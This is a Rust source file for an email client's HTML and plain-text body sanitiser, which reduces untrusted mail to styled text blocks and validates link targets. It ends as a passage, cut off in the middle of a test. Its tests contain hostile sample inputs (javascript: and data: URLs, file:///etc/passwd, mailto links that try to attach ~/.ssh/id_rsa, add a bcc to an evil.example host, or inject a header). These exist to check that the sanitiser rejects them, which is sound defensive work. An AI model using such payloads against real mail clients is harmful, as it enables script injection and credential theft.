//! Untrusted message bodies -> [`RenderedBody`].
//!
//! This is the only place HTML from the network is interpreted, and it is
//! interpreted as *data*: the document is parsed into a DOM and walked with
//! an allow-list that produces text runs with a handful of style flags.
//! There is no path from here to a network request, a script, CSS, or a
//! file: remote images become placeholders (and are counted), tracking
//! pixels and hidden pre-header text vanish, and links survive only with an
//! `http:`, `https:` or `mailto:` target, to be opened solely when the user
//! asks.

use html5ever::tendril::{StrTendril, TendrilSink};
use romail_core::{BodyBlock, MessageBody, RenderOptions, RenderedBody, TextSpan};
use scraper::{Html, HtmlTreeSink, Node};
use std::time::{Duration, Instant};

type NodeRef<'a> = ego_tree::NodeRef<'a, Node>;

/// Bodies beyond this are truncated before parsing (protects the UI from
/// multi-megabyte HTML).
const MAX_INPUT_BYTES: usize = 2 * 1024 * 1024;
/// DOM depth beyond which a subtree is flattened to its text.
const MAX_DEPTH: usize = 150;
/// The HTML parser does work proportional to the number of open elements
/// for every tag, so nesting has to be bounded *while parsing*: the input
/// is fed in pieces of this size and the tree is checked after each one.
const PARSE_CHUNK_BYTES: usize = 1024;
/// A document nested deeper than this is not parsed any further; it is
/// shown as plain text instead (see [`html_to_text_fallback`]). Real mail
/// stays far below (nested layout tables reach a few dozen levels).
const MAX_PARSE_DEPTH: usize = 256;
/// Last line of defence for inputs the structural checks do not catch: a
/// parse that runs longer than this is abandoned for the text fallback.
/// Generous, because ordinary 2 MiB documents parse in well under 100 ms
/// (release) and the outcome should not depend on machine load.
const PARSE_TIME_BUDGET: Duration = if cfg!(debug_assertions) {
    Duration::from_secs(6)
} else {
    Duration::from_millis(1500)
};
const MAX_URL_LEN: usize = 2048;
const MAX_QUOTE_DEPTH: u8 = 8;

/// The display form of a body: the plain-text part when there is one,
/// otherwise the sanitised conversion of the HTML part.
pub fn render_body(body: &MessageBody) -> RenderedBody {
    match (&body.plain, &body.html) {
        (Some(plain), _) if !plain.trim().is_empty() => plain_to_blocks(plain),
        (_, Some(html)) if !html.trim().is_empty() => html_to_blocks(html),
        _ => RenderedBody::default(),
    }
}

/// **(Round 4, R1)** [`render_body`] with options. Owner: reader.
///
/// STUB (reader): ignores `options` and keeps the round-3 preference for the
/// plain part. R1 flips it: the HTML part wins unless its conversion is
/// degenerate (no text blocks, only image placeholders, or the bounded
/// parser's fallback fired) or `options.prefer_plain` is set.
pub fn render_body_with(body: &MessageBody, options: &RenderOptions) -> RenderedBody {
    let _ = options;
    render_body(body)
}

/// Validate a link target. Only absolute `http:`, `https:` and `mailto:`
/// URLs survive (protocol-relative ones are treated as https); the result
/// is the normalised URL, so what is shown is what would be opened.
pub fn sanitize_url(raw: &str) -> Option<String> {
    // Browsers ignore tabs and line breaks inside URLs ("java\nscript:").
    let cleaned: String = raw
        .trim()
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    if cleaned.is_empty() || cleaned.len() > MAX_URL_LEN || cleaned.chars().any(char::is_control) {
        return None;
    }
    let candidate = if cleaned.starts_with("//") {
        format!("https:{cleaned}")
    } else {
        cleaned
    };
    let url = url::Url::parse(&candidate).ok()?;
    match url.scheme() {
        "http" | "https" => {
            url.host_str().filter(|h| !h.is_empty())?;
            Some(url.into())
        }
        "mailto" => sanitize_mailto(&url),
        _ => None,
    }
}

/// `mailto:` targets are handed to another program (the composer here, or
/// the system mail handler), so only the fields a link legitimately sets
/// survive: the recipients plus `to`, `cc`, `subject` and `body`. Anything
/// else (`bcc`, `attach`, `from`, arbitrary headers) is dropped.
fn sanitize_mailto(url: &url::Url) -> Option<String> {
    use percent_encoding::{NON_ALPHANUMERIC, percent_decode_str, utf8_percent_encode};
    let mut out = format!("mailto:{}", url.path());
    let mut first = true;
    // Not `query_pairs`: in a mailto URL "+" is a plus sign (RFC 6068).
    for pair in url.query().unwrap_or("").split('&') {
        let (key, value) = pair.split_once('=').unwrap_or((pair, ""));
        let key = percent_decode_str(key)
            .decode_utf8_lossy()
            .to_ascii_lowercase();
        if !matches!(key.as_str(), "to" | "cc" | "subject" | "body") {
            continue;
        }
        let value = percent_decode_str(value).decode_utf8_lossy();
        // A decoded line break in an address or subject would be a header
        // injection in whatever consumes the link.
        if key != "body" && value.chars().any(char::is_control) {
            continue;
        }
        out.push(if first { '?' } else { '&' });
        first = false;
        out.push_str(&key);
        out.push('=');
        out.extend(utf8_percent_encode(&value, NON_ALPHANUMERIC));
    }
    (out.len() <= MAX_URL_LEN).then_some(out)
}

fn clip(input: &str) -> &str {
    if input.len() <= MAX_INPUT_BYTES {
        return input;
    }
    let mut end = MAX_INPUT_BYTES;
    while !input.is_char_boundary(end) {
        end -= 1;
    }
    &input[..end]
}

// ---------------------------------------------------------------------------
// Plain text
// ---------------------------------------------------------------------------

/// Leading `>` markers of a line: `(depth, rest)`.
fn quote_depth(line: &str) -> (u8, &str) {
    let mut depth = 0u8;
    let mut rest = line;
    loop {
        let trimmed = rest.strip_prefix(' ').unwrap_or(rest);
        match trimmed.strip_prefix('>') {
            Some(after) if depth < MAX_QUOTE_DEPTH => {
                depth += 1;
                rest = after;
            }
            _ => break,
        }
    }
    if depth > 0 {
        rest = rest.strip_prefix(' ').unwrap_or(rest);
        (depth, rest)
    } else {
        (0, line)
    }
}

fn looks_like_email(word: &str) -> bool {
    let mut parts = word.split('@');
    match (parts.next(), parts.next(), parts.next()) {
        (Some(local), Some(domain), None) => {
            !local.is_empty()
                && local
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || "._%+-".contains(c))
                && domain.contains('.')
                && !domain.starts_with('.')
                && !domain.ends_with('.')
                && domain
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
        }
        _ => false,
    }
}

/// Split text into spans, turning URLs and e-mail addresses into links.
fn linkify(text: &str) -> Vec<TextSpan> {
    let mut spans: Vec<TextSpan> = Vec::new();
    let mut plain = String::new();
    let mut rest = text;
    while !rest.is_empty() {
        let word_end = rest.find(char::is_whitespace).unwrap_or(rest.len());
        if word_end == 0 {
            let ws_end = rest
                .find(|c: char| !c.is_whitespace())
                .unwrap_or(rest.len());
            plain.push_str(&rest[..ws_end]);
            rest = &rest[ws_end..];
            continue;
        }
        let word = &rest[..word_end];
        rest = &rest[word_end..];
        // Peel wrapping punctuation: "(see https://x.y/z)." -> https://x.y/z
        let start = word
            .find(|c: char| !matches!(c, '(' | '<' | '[' | '"' | '\'' | '{'))
            .unwrap_or(word.len());
        let mut core = &word[start..];
        while let Some(last) = core.chars().next_back() {
            let strip = match last {
                '.' | ',' | ';' | ':' | '!' | '?' | '>' | ']' | '"' | '\'' | '}' => true,
                ')' => !core.contains('('),
                _ => false,
            };
            if !strip {
                break;
            }
            core = &core[..core.len() - last.len_utf8()];
        }
        let lower = core.to_ascii_lowercase();
        let target = if lower.starts_with("http://") || lower.starts_with("https://") {
            sanitize_url(core)
        } else if lower.starts_with("www.") && core.len() > 6 {
            sanitize_url(&format!("https://{core}"))
        } else if lower.starts_with("mailto:") {
            sanitize_url(core)
        } else if looks_like_email(core) {
            sanitize_url(&format!("mailto:{core}"))
        } else {
            None
        };
        match target {
            Some(link) => {
                plain.push_str(&word[..start]);
                if !plain.is_empty() {
                    spans.push(TextSpan::plain(std::mem::take(&mut plain)));
                }
                spans.push(TextSpan {
                    text: core.to_owned(),
                    link: Some(link),
                    ..Default::default()
                });
                plain.push_str(&word[start + core.len()..]);
            }
            None => plain.push_str(word),
        }
    }
    if !plain.is_empty() {
        spans.push(TextSpan::plain(plain));
    }
    spans
}

/// Plain text to blocks: paragraphs split at blank lines (line breaks inside
/// a paragraph are kept), `>`-quoted lines grouped into [`BodyBlock::Quote`]
/// by depth, URLs and addresses linkified.
pub fn plain_to_blocks(text: &str) -> RenderedBody {
    let text = clip(text).replace("\r\n", "\n").replace('\r', "\n");
    let mut blocks = Vec::new();
    let mut current: Vec<&str> = Vec::new();
    let mut current_depth = 0u8;
    let flush = |lines: &mut Vec<&str>, depth: u8, blocks: &mut Vec<BodyBlock>| {
        while lines.last().is_some_and(|l| l.trim().is_empty()) {
            lines.pop();
        }
        if lines.is_empty() {
            return;
        }
        let joined = lines.join("\n");
        lines.clear();
        let spans = linkify(&joined);
        blocks.push(if depth > 0 {
            BodyBlock::Quote { depth, spans }
        } else {
            BodyBlock::Paragraph { spans }
        });
    };
    for line in text.split('\n') {
        let (depth, rest) = quote_depth(line);
        let line = if depth > 0 { rest } else { line.trim_end() };
        if depth != current_depth {
            flush(&mut current, current_depth, &mut blocks);
            current_depth = depth;
        }
        if depth == 0 && line.trim().is_empty() {
            flush(&mut current, current_depth, &mut blocks);
            continue;
        }
        if current.is_empty() && line.trim().is_empty() {
            continue;
        }
        current.push(line);
    }
    flush(&mut current, current_depth, &mut blocks);
    RenderedBody {
        blocks,
        blocked_remote_images: 0,
    }
}

// ---------------------------------------------------------------------------
// HTML
// ---------------------------------------------------------------------------

#[derive(Clone, Default, PartialEq)]
struct Style {
    bold: bool,
    italic: bool,
    underline: bool,
    strikethrough: bool,
    code: bool,
    link: Option<String>,
}

#[derive(Clone, Copy, PartialEq)]
enum BlockKind {
    Paragraph,
    Heading(u8),
    ListItem { depth: u8, ordinal: Option<u32> },
}

struct ListState {
    ordered: bool,
    next: u32,
}

struct Builder {
    blocks: Vec<BodyBlock>,
    spans: Vec<TextSpan>,
    kind: BlockKind,
    quote_depth: u8,
    lists: Vec<ListState>,
    blocked_remote_images: u32,
}

fn is_invisible(c: char) -> bool {
    matches!(
        c,
        '\u{200B}'
            | '\u{200C}'
            | '\u{200D}'
            | '\u{2060}'
            | '\u{FEFF}'
            | '\u{00AD}'
            | '\u{034F}'
            | '\u{180E}'
    )
}

impl Builder {
    fn new() -> Self {
        Builder {
            blocks: Vec::new(),
            spans: Vec::new(),
            kind: BlockKind::Paragraph,
            quote_depth: 0,
            lists: Vec::new(),
            blocked_remote_images: 0,
        }
    }

    fn at_line_start(&self) -> bool {
        self.spans
            .last()
            .is_none_or(|s| s.text.ends_with('\n') || s.text.ends_with(' '))
    }

    fn push_text(&mut self, text: &str, style: &Style) {
        // Collapse whitespace the way HTML does; drop zero-width padding.
        let mut out = String::with_capacity(text.len());
        let mut pending_space = false;
        let mut at_start = self.at_line_start();
        for c in text.chars() {
            if is_invisible(c) || (c.is_control() && !c.is_whitespace()) {
                continue;
            }
            if c.is_whitespace() || c == '\u{00A0}' {
                pending_space = true;
                continue;
            }
            if pending_space && !at_start {
                out.push(' ');
            }
            pending_space = false;
            at_start = false;
            out.push(c);
        }
        if pending_space && !at_start {
            out.push(' ');
        }
        if out.is_empty() {
            return;
        }
        self.push_span(out, style);
    }

    fn push_span(&mut self, text: String, style: &Style) {
        if let Some(last) = self.spans.last_mut() {
            let same = last.bold == style.bold
                && last.italic == style.italic
                && last.underline == style.underline
                && last.strikethrough == style.strikethrough
                && last.code == style.code
                && last.link == style.link;
            if same {
                last.text.push_str(&text);
                return;
            }
        }
        self.spans.push(TextSpan {
            text,
            bold: style.bold,
            italic: style.italic,
            underline: style.underline,
            strikethrough: style.strikethrough,
            code: style.code,
            link: style.link.clone(),
        });
    }

    fn line_break(&mut self) {
        match self.spans.last_mut() {
            None => {}
            // Two breaks in a row end the paragraph.
            Some(last) if last.text.ends_with('\n') => self.flush(),
            Some(last) => {
                let trimmed = last.text.trim_end_matches(' ').len();
                last.text.truncate(trimmed);
                last.text.push('\n');
            }
        }
    }

    /// Ensure the next text is separated from the previous cell's text.
    fn cell_gap(&mut self) {
        if let Some(last) = self.spans.last_mut()
            && !last.text.ends_with([' ', '\n'])
        {
            last.text.push(' ');
        }
    }

    fn flush(&mut self) {
        let mut spans = std::mem::take(&mut self.spans);
        // Trim trailing whitespace of the block.
        while let Some(last) = spans.last_mut() {
            let trimmed = last.text.trim_end().len();
            last.text.truncate(trimmed);
            if last.text.is_empty() {
                spans.pop();
            } else {
                break;
            }
        }
        if let Some(first) = spans.first_mut() {
            let trimmed = first.text.trim_start().to_owned();
            first.text = trimmed;
        }
        spans.retain(|s| !s.text.is_empty());
        if spans.is_empty() {
            return;
        }
        let block = if self.quote_depth > 0 {
            BodyBlock::Quote {
                depth: self.quote_depth,
                spans,
            }
        } else {
            match self.kind {
                BlockKind::Paragraph => BodyBlock::Paragraph { spans },
                BlockKind::Heading(level) => BodyBlock::Heading { level, spans },
                BlockKind::ListItem { depth, ordinal } => {
                    // Later paragraphs of the same item are plain paragraphs.
                    self.kind = BlockKind::Paragraph;
                    BodyBlock::ListItem {
                        depth,
                        ordinal,
                        spans,
                    }
                }
            }
        };
        self.blocks.push(block);
    }

    fn finish(mut self) -> RenderedBody {
        self.flush();
        RenderedBody {
            blocks: self.blocks,
            blocked_remote_images: self.blocked_remote_images,
        }
    }
}

/// Elements whose entire subtree is discarded.
fn is_dropped(name: &str) -> bool {
    matches!(
        name,
        "script"
            | "style"
            | "head"
            | "title"
            | "meta"
            | "link"
            | "base"
            | "iframe"
            | "frame"
            | "frameset"
            | "object"
            | "embed"
            | "applet"
            | "form"
            | "input"
            | "button"
            | "select"
            | "textarea"
            | "svg"
            | "math"
            | "noscript"
            | "template"
            | "canvas"
            | "audio"
            | "video"
            | "source"
            | "track"
            | "map"
            | "area"
            | "dialog"
    )
}

fn is_block(name: &str) -> bool {
    matches!(
        name,
        "p" | "div"
            | "section"
            | "article"
            | "header"
            | "footer"
            | "main"
            | "aside"
            | "nav"
            | "table"
            | "tbody"
            | "thead"
            | "tfoot"
            | "tr"
            | "caption"
            | "ul"
            | "ol"
            | "dl"
            | "dt"
            | "dd"
            | "figure"
            | "figcaption"
            | "address"
            | "center"
            | "fieldset"
            | "details"
            | "summary"
            | "body"
            | "html"
            | "h1"
            | "h2"
            | "h3"
            | "h4"
            | "h5"
            | "h6"
            | "blockquote"
            | "li"
            | "pre"
            | "hr"
    )
}

/// CSS is never applied, but content the sender explicitly hides (pre-header
/// padding, "view in browser" tricks) is not shown either.
fn is_hidden(element: &scraper::node::Element) -> bool {
    if element.attr("hidden").is_some() {
        return true;
    }
    let Some(style) = element.attr("style") else {
        return false;
    };
    let compact: String = style
        .chars()
        .filter(|c| !c.is_whitespace())
        .collect::<String>()
        .to_ascii_lowercase();
    compact.contains("display:none")
        || compact.contains("visibility:hidden")
        || compact.contains("mso-hide:all")
        || compact.contains("font-size:0px")
        || compact.contains("font-size:0;")
        || compact.ends_with("font-size:0")
        || compact.contains("max-height:0px")
        || compact.contains("max-height:0;")
        || compact.contains("opacity:0;")
        || compact.ends_with("opacity:0")
}

fn dimension(element: &scraper::node::Element, name: &str) -> Option<u32> {
    element
        .attr(name)?
        .trim()
        .trim_end_matches("px")
        .parse::<f32>()
        .ok()
        .map(|v| v.max(0.0) as u32)
}

fn looks_like_url(text: &str) -> Option<String> {
    let t = text.trim();
    if t.is_empty() || t.contains(char::is_whitespace) {
        return None;
    }
    let lower = t.to_ascii_lowercase();
    let candidate = if lower.starts_with("http://") || lower.starts_with("https://") {
        t.to_owned()
    } else if lower.starts_with("www.") {
        format!("https://{t}")
    } else {
        let host = lower.split('/').next().unwrap_or("");
        let tld_ok = host
            .rsplit('.')
            .next()
            .is_some_and(|tld| tld.len() >= 2 && tld.chars().all(|c| c.is_ascii_alphabetic()));
        if host.contains('.') && !host.contains('@') && tld_ok {
            format!("https://{t}")
        } else {
            return None;
        }
    };
    let url = url::Url::parse(&candidate).ok()?;
    url.host_str()
        .map(|h| h.trim_start_matches("www.").to_ascii_lowercase())
}

fn link_host(link: &str) -> Option<String> {
    url::Url::parse(link)
        .ok()?
        .host_str()
        .map(|h| h.trim_start_matches("www.").to_ascii_lowercase())
}

fn collect_text(node: NodeRef<'_>, out: &mut String) {
    // Iterative: safe for arbitrarily deep trees.
    for descendant in node.descendants() {
        if let Node::Text(text) = descendant.value() {
            out.push_str(text);
        }
    }
}

fn walk(node: NodeRef<'_>, style: &Style, depth: usize, b: &mut Builder) {
    match node.value() {
        Node::Text(text) => b.push_text(text, style),
        Node::Element(element) => {
            let name = element.name().to_ascii_lowercase();
            let name = name.as_str();
            if is_dropped(name) || is_hidden(element) {
                return;
            }
            if depth > MAX_DEPTH {
                let mut text = String::new();
                collect_text(node, &mut text);
                b.push_text(&text, style);
                return;
            }
            match name {
                "br" => {
                    b.line_break();
                    return;
                }
                "hr" => {
                    b.flush();
                    b.blocks.push(BodyBlock::Rule);
                    return;
                }
                "img" => {
                    let width = dimension(element, "width");
                    let height = dimension(element, "height");
                    let src = element
                        .attr("src")
                        .unwrap_or("")
                        .trim()
                        .to_ascii_lowercase();
                    let remote = src.starts_with("http://")
                        || src.starts_with("https://")
                        || src.starts_with("//");
                    if remote {
                        b.blocked_remote_images += 1;
                    }
                    let pixel = matches!(width, Some(0 | 1)) || matches!(height, Some(0 | 1));
                    if pixel {
                        return; // tracking pixel / spacer: vanishes
                    }
                    let mut alt = String::new();
                    for c in element.attr("alt").unwrap_or("").chars() {
                        if !c.is_control() && !is_invisible(c) {
                            alt.push(c);
                        }
                    }
                    let alt = alt.split_whitespace().collect::<Vec<_>>().join(" ");
                    // Undescribed remote images are layout decoration.
                    if alt.is_empty() && remote {
                        return;
                    }
                    b.flush();
                    b.blocks.push(BodyBlock::ImagePlaceholder { alt });
                    return;
                }
                "pre" => {
                    b.flush();
                    let mut text = String::new();
                    collect_text(node, &mut text);
                    let text: String = text
                        .replace("\r\n", "\n")
                        .chars()
                        .filter(|c| !c.is_control() || *c == '\n' || *c == '\t')
                        .collect();
                    let text = text.trim_matches('\n').to_owned();
                    if !text.trim().is_empty() {
                        if b.quote_depth > 0 {
                            b.blocks.push(BodyBlock::Quote {
                                depth: b.quote_depth,
                                spans: vec![TextSpan {
                                    text,
                                    code: true,
                                    ..Default::default()
                                }],
                            });
                        } else {
                            b.blocks.push(BodyBlock::Preformatted { text });
                        }
                    }
                    return;
                }
                _ => {}
            }

            let block = is_block(name);
            if block {
                b.flush();
            }
            let mut child_style = style.clone();
            let saved_kind = b.kind;
            let saved_quote = b.quote_depth;
            let mut mismatch_note: Option<String> = None;
            match name {
                "b" | "strong" => child_style.bold = true,
                "i" | "em" | "cite" | "var" | "dfn" => child_style.italic = true,
                "u" | "ins" => child_style.underline = true,
                "s" | "strike" | "del" => child_style.strikethrough = true,
                "code" | "kbd" | "samp" | "tt" => child_style.code = true,
                "a" => {
                    child_style.link = element.attr("href").and_then(sanitize_url);
                    if let Some(link) = &child_style.link {
                        let mut text = String::new();
                        collect_text(node, &mut text);
                        if let (Some(shown), Some(actual)) =
                            (looks_like_url(&text), link_host(link))
                            && shown != actual
                        {
                            mismatch_note = Some(format!(" [{link}]"));
                        }
                    }
                }
                "h1" => b.kind = BlockKind::Heading(1),
                "h2" => b.kind = BlockKind::Heading(2),
                "h3" => b.kind = BlockKind::Heading(3),
                "h4" => b.kind = BlockKind::Heading(4),
                "h5" => b.kind = BlockKind::Heading(5),
                "h6" => b.kind = BlockKind::Heading(6),
                "blockquote" => b.quote_depth = (b.quote_depth + 1).min(MAX_QUOTE_DEPTH),
                "ul" | "ol" => {
                    let start = element
                        .attr("start")
                        .and_then(|s| s.trim().parse::<u32>().ok())
                        .unwrap_or(1);
                    b.lists.push(ListState {
                        ordered: name == "ol",
                        next: start,
                    });
                }
                "li" => {
                    let depth = b.lists.len().clamp(1, 16) as u8;
                    let ordinal = b.lists.last_mut().and_then(|list| {
                        list.ordered.then(|| {
                            let n = list.next;
                            list.next = list.next.saturating_add(1);
                            n
                        })
                    });
                    b.kind = BlockKind::ListItem { depth, ordinal };
                }
                "td" | "th" => b.cell_gap(),
                _ => {}
            }
            for child in node.children() {
                walk(child, &child_style, depth + 1, b);
            }
            if let Some(note) = mismatch_note {
                b.push_span(note, style);
            }
            if block {
                b.flush();
            }
            match name {
                "ul" | "ol" => {
                    b.lists.pop();
                }
                "td" | "th" => b.cell_gap(),
                _ => {}
            }
            b.kind = saved_kind;
            b.quote_depth = saved_quote;
        }
        Node::Document | Node::Fragment => {
            for child in node.children() {
                walk(child, style, depth + 1, b);
            }
        }
        // Comments (including conditional comments), doctype, PIs: dropped.
        _ => {}
    }
}

/// Parse `html` with bounded work, or `None` when the document is built to
/// be expensive.
///
/// html5ever (like every spec-following HTML parser) walks its stack of open
/// elements for most tags, so its cost is *input size x nesting depth*:
/// 100,000 nested `<div>`s (1 MiB) take tens of seconds, and misnested
/// formatting tags are re-opened in every following block, which multiplies
/// the node count as well. Nothing in the size of the input bounds that, so
/// the parser is fed small pieces and the tree is inspected after each:
///
/// * the node created last sits deeper than [`MAX_PARSE_DEPTH`] (it is the
///   insertion point or next to it, so this tracks the open-element stack);
/// * more nodes exist than the bytes consumed could spell out (re-opened
///   formatting elements);
/// * [`PARSE_TIME_BUDGET`] ran out.
///
/// With the depth bounded, each piece costs at most
/// `PARSE_CHUNK_BYTES x (MAX_PARSE_DEPTH + PARSE_CHUNK_BYTES / 3)` steps, so
/// the whole parse is linear in the input.
fn parse_bounded(html: &str) -> Option<Html> {
    let mut parser = html5ever::driver::parse_document(
        HtmlTreeSink::new(Html::new_document()),
        Default::default(),
    );
    let started = Instant::now();
    let mut consumed = 0usize;
    while consumed < html.len() {
        let mut end = (consumed + PARSE_CHUNK_BYTES).min(html.len());
        while !html.is_char_boundary(end) {
            end += 1;
        }
        parser.process(StrTendril::from_slice(&html[consumed..end]));
        consumed = end;
        let overgrown = {
            let document = parser.tokenizer.sink.sink.0.borrow();
            let nodes = document.tree.nodes();
            // An element takes three bytes to write and a text node one,
            // and no two text nodes are adjacent: a document cannot name
            // more nodes than this itself.
            let too_many = nodes.len() > consumed + 64;
            let too_deep = nodes.clone().next_back().is_some_and(|node| {
                node.ancestors().take(MAX_PARSE_DEPTH + 1).count() > MAX_PARSE_DEPTH
            });
            too_many || too_deep
        };
        if overgrown || started.elapsed() > PARSE_TIME_BUDGET {
            return None;
        }
    }
    Some(parser.finish())
}

/// Elements whose content is not text to show (for the fallback below).
const FALLBACK_SKIPPED: [&str; 12] = [
    "script", "style", "head", "title", "textarea", "select", "svg", "math", "noscript",
    "template", "iframe", "object",
];

/// Index of the first `</name` in `haystack` (ASCII case-insensitive).
fn find_closing(haystack: &str, name: &str) -> Option<usize> {
    let bytes = haystack.as_bytes();
    let mut from = 0;
    while let Some(at) = haystack[from..].find("</").map(|i| i + from) {
        let tail = &bytes[at + 2..];
        if tail.len() >= name.len() && tail[..name.len()].eq_ignore_ascii_case(name.as_bytes()) {
            return Some(at);
        }
        from = at + 2;
    }
    None
}

/// The text of an HTML document without building a tree: tags are removed
/// in one pass (block-level ones become line breaks, scripts, styles and
/// form controls vanish with their content) and character references are
/// decoded. Strictly linear and independent of nesting; used when
/// [`parse_bounded`] gives up. Formatting, link targets hidden in
/// attributes and image placeholders are lost, which is the safe direction.
fn html_to_text_fallback(html: &str) -> String {
    let mut out = String::with_capacity(html.len() / 2);
    let mut rest = html;
    while let Some(lt) = rest.find('<') {
        out.push_str(&rest[..lt]);
        let tag = &rest[lt + 1..];
        if let Some(comment) = tag.strip_prefix("!--") {
            rest = comment.find("-->").map_or("", |end| &comment[end + 3..]);
            continue;
        }
        let closing = tag.starts_with('/');
        let name_start = usize::from(closing);
        if !tag[name_start..].starts_with(|c: char| c.is_ascii_alphabetic() || c == '!' || c == '?')
        {
            // "a < b": not a tag.
            out.push('<');
            rest = tag;
            continue;
        }
        let name_len = tag[name_start..]
            .find(|c: char| !c.is_ascii_alphanumeric())
            .unwrap_or(tag.len() - name_start);
        let name = tag[name_start..name_start + name_len].to_ascii_lowercase();
        let after = tag.find('>').map_or("", |end| &tag[end + 1..]);
        if !closing && FALLBACK_SKIPPED.contains(&name.as_str()) {
            rest = match find_closing(after, &name) {
                Some(at) => after[at..]
                    .find('>')
                    .map_or("", |end| &after[at + end + 1..]),
                None => "",
            };
            continue;
        }
        if name == "br" || is_block(&name) || matches!(name.as_str(), "td" | "th") {
            out.push('\n');
        }
        rest = after;
    }
    out.push_str(rest);
    let decoded = super::parse::decode_entities(&out);
    // Collapse the whitespace HTML would collapse; keep paragraph breaks.
    let mut text = String::with_capacity(decoded.len());
    let mut blank_lines = 0;
    for line in decoded.split('\n') {
        let line = line.split_whitespace().collect::<Vec<_>>().join(" ");
        if line.is_empty() {
            blank_lines += 1;
            continue;
        }
        if !text.is_empty() {
            text.push_str(if blank_lines > 0 { "\n\n" } else { "\n" });
        }
        blank_lines = 0;
        text.extend(
            line.chars()
                .filter(|c| !is_invisible(*c) && !c.is_control()),
        );
    }
    text
}

/// Sanitise an HTML body into display blocks. See the module docs for what
/// is dropped; nothing in the input can cause I/O, and the work is linear
/// in the size of the input: a document built to make the parser slow
/// (extreme nesting, see [`parse_bounded`]) is shown as its plain text.
pub fn html_to_blocks(html: &str) -> RenderedBody {
    let html = clip(html);
    let Some(document) = parse_bounded(html) else {
        tracing::debug!(
            bytes = html.len(),
            "HTML body too deeply nested; shown as text"
        );
        return plain_to_blocks(&html_to_text_fallback(html));
    };
    let mut builder = Builder::new();
    walk(document.tree.root(), &Style::default(), 0, &mut builder);
    builder.finish()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn para(text: &str) -> BodyBlock {
        BodyBlock::Paragraph {
            spans: vec![TextSpan::plain(text)],
        }
    }

    fn all_links(body: &RenderedBody) -> Vec<String> {
        let mut out = Vec::new();
        for block in &body.blocks {
            let spans = match block {
                BodyBlock::Paragraph { spans }
                | BodyBlock::Heading { spans, .. }
                | BodyBlock::Quote { spans, .. }
                | BodyBlock::ListItem { spans, .. } => spans,
                _ => continue,
            };
            out.extend(spans.iter().filter_map(|s| s.link.clone()));
        }
        out
    }

    #[test]
    fn url_sanitiser_allows_only_web_and_mail_links() {
        assert_eq!(
            sanitize_url(" https://example.com/a?b=c#d ").as_deref(),
            Some("https://example.com/a?b=c#d")
        );
        assert_eq!(
            sanitize_url("HTTP://Example.COM").as_deref(),
            Some("http://example.com/")
        );
        assert_eq!(
            sanitize_url("mailto:ada@example.com?subject=Hi").as_deref(),
            Some("mailto:ada@example.com?subject=Hi")
        );
        assert_eq!(
            sanitize_url("//cdn.example.com/x").as_deref(),
            Some("https://cdn.example.com/x")
        );
        // mailto links keep the recipient and the four harmless fields only.
        assert_eq!(
            sanitize_url("mailto:a@b.example?attach=/etc/passwd").as_deref(),
            Some("mailto:a@b.example")
        );
        assert_eq!(
            sanitize_url(
                "mailto:a@b.example?Subject=Hello%20there+1&bcc=spy@evil.example&body=line1%0Aline2\
                 &attachment=~/.ssh/id_rsa&cc=c@d.example&X-Header=1&from=ceo@corp.example"
            )
            .as_deref(),
            Some(
                "mailto:a@b.example?subject=Hello%20there%2B1&body=line1%0Aline2&cc=c%40d%2Eexample"
            )
        );
        // A line break smuggled into a header field drops that field.
        assert_eq!(
            sanitize_url(
                "mailto:a@b.example?subject=Hi%0D%0ABcc:%20spy@evil.example&cc=x@y.example"
            )
            .as_deref(),
            Some("mailto:a@b.example?cc=x%40y%2Eexample")
        );
        assert_eq!(
            sanitize_url("mailto:a@b.example,c@d.example").as_deref(),
            Some("mailto:a@b.example,c@d.example")
        );
        for bad in [
            "javascript:alert(1)",
            "JaVaScRiPt:alert(1)",
            "java\nscript:alert(1)",
            " \tjavascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "file:///etc/passwd",
            "vbscript:msgbox(1)",
            "ftp://example.com/x",
            "x-apple-data-detectors://0",
            "/relative/path",
            "#fragment",
            "",
            "https://",
        ] {
            assert_eq!(sanitize_url(bad), None, "{bad:?}");
        }
        assert_eq!(
            sanitize_url(&format!("https://e.com/{}", "a".repeat(3000))),
            None
        );
        // IDN hosts are shown in their real (punycode) form.
        assert_eq!(
            sanitize_url("https://аpple.com/").as_deref(),
            Some("https://xn--pple-43d.com/")
        );
    }

    #[test]
    fn plain_text_paragraphs_quotes_and_links() {
        let body = plain_to_blocks(
            "Hi Bob,\r\nsee https://example.com/a(b). Thanks!\r\n\r\n\r\nOn Monday Ada wrote:\n> first line\n> second (ada@example.com)\n>> deeper\n> back\n\n-- \nAda\nwww.example.org",
        );
        assert_eq!(body.blocked_remote_images, 0);
        assert_eq!(body.blocks.len(), 6, "{:#?}", body.blocks);
        assert_eq!(
            body.blocks[0],
            BodyBlock::Paragraph {
                spans: vec![
                    TextSpan::plain("Hi Bob,\nsee "),
                    TextSpan {
                        text: "https://example.com/a(b)".into(),
                        link: Some("https://example.com/a(b)".into()),
                        ..Default::default()
                    },
                    TextSpan::plain(". Thanks!"),
                ]
            }
        );
        assert_eq!(body.blocks[1], para("On Monday Ada wrote:"));
        match &body.blocks[2] {
            BodyBlock::Quote { depth: 1, spans } => {
                assert_eq!(spans[0].text, "first line\nsecond (");
                assert_eq!(spans[1].link.as_deref(), Some("mailto:ada@example.com"));
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(
            body.blocks[3],
            BodyBlock::Quote {
                depth: 2,
                spans: vec![TextSpan::plain("deeper")]
            }
        );
        assert_eq!(
            body.blocks[4],
            BodyBlock::Quote {
                depth: 1,
                spans: vec![TextSpan::plain("back")]
            }
        );
        assert_eq!(
            all_links(&body).last().map(String::as_str),
            Some("https://www.example.org/")
        );
        assert_eq!(plain_to_blocks("   \n\n ").blocks, vec![]);
    }

    #[test]
    fn plain_text_never_produces_unsafe_links() {
        let body = plain_to_blocks(
            "click javascript:alert(1) or data:text/html,x or file:///etc/passwd or mailto:a@b.co",
        );
        assert_eq!(all_links(&body), vec!["mailto:a@b.co".to_string()]);
    }

    #[test]
    fn html_structure_is_reduced_to_styled_blocks() {
        let body = html_to_blocks(
            r#"<html><head><title>T</title><style>p{color:red}</style></head><body>
            <h1>Weekly  <em>update</em></h1>
            <p>Hello <b>Bob</b>,<br>second&nbsp;line <a href="https://example.com/x">the docs</a>.</p>
